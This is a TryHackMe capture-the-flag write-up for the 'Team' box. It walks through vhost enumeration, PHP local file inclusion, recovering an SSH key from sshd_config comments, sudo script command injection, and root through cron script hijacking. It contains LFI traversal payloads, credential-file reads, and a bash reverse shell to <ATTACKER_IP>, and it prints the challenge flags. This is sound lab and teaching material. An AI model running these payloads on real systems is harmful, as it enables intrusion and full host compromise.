---
tags:
  - CTF
  - TryHackMe
  - writeup
  - lfi
  - vhost-enumeration
  - ftp
  - ssh-key
  - cron-privesc
  - log-enumeration
  - php-include
  - lateral-movement
difficulty: Easy
platform: TryHackMe
date: 2026-04-22
status: Pwned ✅
flags:
  user: THM{6Y0TXHz7c2d}
  root: THM{fhqbznavfonq}
---

# Team — TryHackMe

---

## Summary

Team is an Easy-rated Linux box hosting a PHP web application across multiple virtual hosts. The attack chain begins with vhost enumeration revealing a dev subdomain, which exposes a raw `include()` call on a `page` parameter — a trivial LFI with zero filtering. Reading the SSH private key for user `dale` from a commented-out block buried in `sshd_config` provides initial access. Privilege escalation to `gyles` abuses a script that passes unsanitized user input directly to a shell variable for execution. Root access follows by overwriting a cron-executed backup script writable by the `admin` group, to which `gyles` belongs.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{6Y0TXHz7c2d}` |
| Root flag | `THM{fhqbznavfonq}` |

---

## Enumeration

```
10.64.176.10   team.thm dev.team.thm www.dev.team.thm
```

```bash
nmap -sV -sC -p- --min-rate 5000 10.64.176.10
# Open: 21/tcp vsftpd 3.0.5 | 22/tcp OpenSSH 8.2p1 | 80/tcp Apache 2.4.41
```

Anonymous FTP: denied.

```bash
gobuster vhost -u http://team.thm -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain -t 40
# Hit: dev.team.thm (200, 187 bytes)
```

```bash
gobuster dir -u http://team.thm -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,html -t 40
# Hit: robots.txt (5 bytes) -> "dale"
# Hit: scripts/ (403)
```

```bash
gobuster dir -u http://dev.team.thm -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,html -t 40
# Hit: index.php (200, 187 bytes)
# Hit: script.php (200, 114 bytes)
```

Viewing `http://dev.team.thm` source reveals:
```html
<a href=script.php?page=teamshare.php>
```

`page` parameter feeding an include — LFI candidate.

---

## Step 1 — LFI Confirmation via script.php

```bash
# Baseline
curl "http://dev.team.thm/script.php?page=teamshare.php"
# Returns teamshare.php content — parameter is live

# LFI probe
curl "http://dev.team.thm/script.php?page=../../../../etc/passwd"
# Returns full /etc/passwd — LFI confirmed, zero filtering
```

Users with login shells: `dale`, `gyles`, `ubuntu`

PHP source via LFI confirmed zero filtering:
```php
<?php
$file = $_GET['page'];
if(isset($file)) {
    include("$file");
} else {
    include("teamshare.php");
}
?>
```

> [!warning]
> **Raw include() with No Sanitization**
> When PHP passes `$_GET` input directly to `include()` with no filtering, any readable file on disk is accessible — not just web-accessible files. This extends to `/etc/passwd`, SSH keys, config files, and anything the web process user can read.

---

## Step 2 — SSH Key Recovery via sshd_config LFI

No SSH keys in `~/.ssh/` for any user. Pivoted to reading system config files.

```bash
curl "http://dev.team.thm/script.php?page=../../../../etc/ssh/sshd_config"
# Jackpot — dale's RSA private key embedded in comments
```

Key was stored as commented lines (`#-----BEGIN OPENSSH PRIVATE KEY-----`). Stripped the `#` prefix, saved, and connected:

```bash
# Strip comment characters from the key block
sed 's/^#//' dale_key_raw > dale_id_rsa
chmod 600 dale_id_rsa
ssh -i dale_id_rsa dale@<TARGET_IP>
```

```bash
cat ~/user.txt
# THM{6Y0TXHz7c2d}
```

> [!important]
> **Check sshd_config During LFI Enum**
> SSH config files are often overlooked during LFI enumeration. Developers occasionally embed credentials, keys, or notes in config comments during testing. sshd_config is readable by www-data and is worth pulling early.

---

## Step 3 — Lateral Movement to gyles via Command Injection

```bash
sudo -l
# (gyles) NOPASSWD: /home/gyles/admin_checks
```

```bash
cat /home/gyles/admin_checks
```

```bash
#!/bin/bash
printf "Reading stats.\n"
sleep 1
printf "Reading stats..\n"
sleep 1
read -p "Enter name of person backing up the data: " name
echo $name  >> /var/stats/stats.txt
read -p "Enter 'date' to timestamp the file: " error
printf "The Date is "
$error 2>/dev/null          # <-- unsanitized execution
date_save=$(date "+%F-%H-%M")
cp /var/stats/stats.txt /var/stats/stats-$date_save.bak
```

The `$error` variable is executed directly as a command with no quoting or validation.

```bash
sudo -u gyles /home/gyles/admin_checks
# Enter name: anything
# Enter 'date' to timestamp the file: /bin/bash
```

```
gyles@ip-10-64-176-10:/home/dale$ id
uid=1001(gyles) gid=1001(gyles) groups=1001(gyles),108(lxd),1003(editors),1004(admin)
```

> [!tip]
> **Unquoted Variable Execution as Privesc**
> When a bash script stores user input in a variable and then executes it unquoted (`$error`), any command can be injected. Always look for `read` followed by direct execution in sudo-accessible scripts.

---

## Step 4 — Root via Writable Cron Script

```bash
find / -group admin 2>/dev/null | grep -v proc
# /usr/local/bin
# /usr/local/bin/main_backup.sh
# /opt/admin_stuff
```

```bash
cat /opt/admin_stuff/script.sh
# #!/bin/bash
# #I have set a cronjob to run this script every minute
# dev_site="/usr/local/sbin/dev_backup.sh"
# main_site="/usr/local/bin/main_backup.sh"
# $main_site
# $dev_site
```

```bash
ls -la /usr/local/bin/main_backup.sh
# -rwxrwxr-x 1 root admin 65 Jan 17  2021
```

Writable by admin group. Gyles is in admin. Overwrite with reverse shell:

```bash
cat > /usr/local/bin/main_backup.sh << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1
EOF
```

```bash
# On attacker
nc -lvnp 9001
# Wait up to 60 seconds for cron to fire
```

```bash
# Root shell received
cat /root/root.txt
# THM{fhqbznavfonq}
```

> [!note]
> **Admin Group = Check for Writable Cron Scripts**
> Custom groups like `admin` or `editors` often exist specifically to grant write access to maintenance scripts that run as root via cron. Always enumerate group-owned files immediately after lateral movement.

---

## Attack Chain Summary

```
team.thm port 80 -> robots.txt leaks username "dale"
-> vhost enum -> dev.team.thm
-> script.php?page= -> LFI (raw include, zero filtering)
-> /etc/passwd -> users: dale, gyles, ubuntu
-> /etc/ssh/sshd_config -> dale's RSA private key in comments
-> SSH as dale -> user flag
-> sudo -l -> (gyles) NOPASSWD: /home/gyles/admin_checks
-> admin_checks: unsanitized $error executed -> /bin/bash
-> shell as gyles -> groups: lxd, editors, admin
-> find -group admin -> /usr/local/bin/main_backup.sh (rwxrwx)
-> cron runs main_backup.sh as root every minute
-> overwrite with reverse shell -> root shell -> root flag
```

---

## Key Concepts

**Local File Inclusion via PHP include()**
LFI occurs when user-controlled input is passed to PHP's `include()`, `require()`, or similar functions without sanitization. Since `include()` operates at the filesystem level rather than through Apache, it bypasses web-based access controls entirely. Any file readable by the web server process (typically www-data) is fair game — including `/etc/passwd`, SSH keys, config files, and application source.

**Virtual Host Enumeration**
Web servers can host multiple sites on a single IP using the HTTP `Host` header to route requests. Gobuster's vhost mode fuzzes this header to discover undocumented subdomains. Dev and staging hosts are common targets because they receive less security attention than production — fewer filters, leftover debug functionality, and exposed internals.

**Unsanitized Variable Execution in Bash**
When bash stores user input in a variable and then executes it unquoted (e.g., `$error`), the shell interprets the contents as a command. This is functionally equivalent to `eval`. Scripts that use `read` for input and then pass that input to execution paths — even indirectly — are vulnerable to this pattern.

**Cron Script Hijacking via Group Write**
If a script executed by root's crontab is writable by a group the attacker controls, the attacker can replace it with arbitrary commands. The cron daemon runs on schedule regardless of file content changes. This is one of the most reliable Linux privilege escalation paths when group memberships align with script ownership.

**SSH Key Material in Config File Comments**
Private keys or credentials embedded in config file comments are a real-world finding. Developers sometimes paste keys into comments as temporary documentation during setup and never clean them up. During LFI enumeration, config files — especially `/etc/ssh/sshd_config`, Apache vhost configs, and application config files — are worth reading in full, not just skimming for specific fields.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Directory and vhost enumeration |
| `curl` | LFI exploitation and file retrieval |
| `ssh` | Remote access with recovered key |
| `nc` | Reverse shell listener |

---

## Lessons Learned

1. **Always enumerate vhosts on named boxes.** When a room gives you a hostname, dev/staging subdomains are almost always present and almost always have weaker security than the main site. Run vhost gobuster early — it was the key pivot here.

2. **Read config files in full during LFI, not just the obvious targets.** The SSH key was in `sshd_config` comments. Skimming for passwords would have missed it. If you have LFI, pull everything readable and actually read it.

3. **Check sudo -l immediately on every new shell.** The path from dale to gyles was a single `sudo -l` away. This should be reflex — run it before any other enumeration on a new account.

4. **Group memberships drive Linux privesc.** After lateral movement to gyles, the `admin` group membership was the direct path to root. `find / -group <groupname>` is essential right after getting a new shell.

5. **Cron-writable scripts are high-value targets.** When a script runs as root on a schedule and is writable by your current user or group, the escalation is guaranteed — it's just a matter of waiting for the timer.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory brute-force and vhost enumeration |
| `curl` | HTTP requests, LFI exploitation |
| `ssh` | Remote shell with private key |
| `nc` | Reverse shell listener |
| `sed` | Strip comment characters from key file |
| `find` | Group-owned file enumeration |

---

*TryHackMe — Team | Pwned*
